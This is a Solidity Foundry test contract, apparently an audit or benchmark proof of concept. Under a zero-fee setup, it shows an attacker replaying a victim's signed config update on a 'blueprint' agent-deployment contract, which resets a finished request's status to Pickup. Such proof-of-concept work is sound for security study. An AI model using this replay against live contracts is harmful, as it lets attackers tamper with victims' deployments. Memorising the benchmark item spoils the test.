// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_456_L10_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private constant ATTACKER = address(0xBEEF);

    function _setupZeroFee() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createAgent(address victim, bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            pid, "proposal", workerAddress, "server", address(mockToken)
        );
    }

    function _signUpdate(bytes32 pid, string memory cfg) private view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _replay(
        address attacker,
        bytes32 pid,
        bytes32 requestID,
        string memory cfg,
        bytes memory sig
    ) private returns (bool ok) {
        vm.prank(attacker);
        (ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken),
                pid,
                requestID,
                cfg,
                sig
            )
        );
    }

    function _statusOf(bytes32 requestID) private view returns (uint8 status) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status query failed");
        (status, ) = abi.decode(ret, (uint8, address));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);
        _impact("admin_action", 1);
        _impact("cond_zero_fee", 1);

        address victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupZeroFee();

        bytes32 pid = bytes32(uint256(0x1234));
        bytes32 requestID = _createAgent(victim, pid);
        string memory cfg = "updated-config";
        bytes memory sig = _signUpdate(pid, cfg);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, cfg, sig
        );

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, requestID, "proof");
        assertEq(_statusOf(requestID), 5, "expected GeneratedProof before replay");

        bool ok = _replay(ATTACKER, pid, requestID, cfg, sig);
        assertTrue(ok, "zero-fee signature replay failed");
        assertEq(_statusOf(requestID), 2, "replay did not mutate status to Pickup");
    }
}
